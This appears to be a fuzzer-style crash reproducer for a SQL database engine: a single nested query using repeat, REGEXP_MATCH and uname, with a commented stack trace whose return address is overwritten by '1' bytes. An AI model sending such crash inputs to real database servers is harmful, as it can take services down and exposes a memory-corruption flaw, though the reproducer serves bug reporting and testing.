SELECT ( d ( repeat ( ( REGEXP_MATCH ( uname ( '[1, ]' ) , '$123.00' ) ) , 10000 ) ) );
/*
[force_exit_all] #0 0x854d6c (box_wide_string_as_narrow+0x25c)
[force_exit_all] #1 0x9e9916 (bif_string_date+0x266)
[force_exit_all] #2 0x3131313131313131 -- no symbol name found
*/
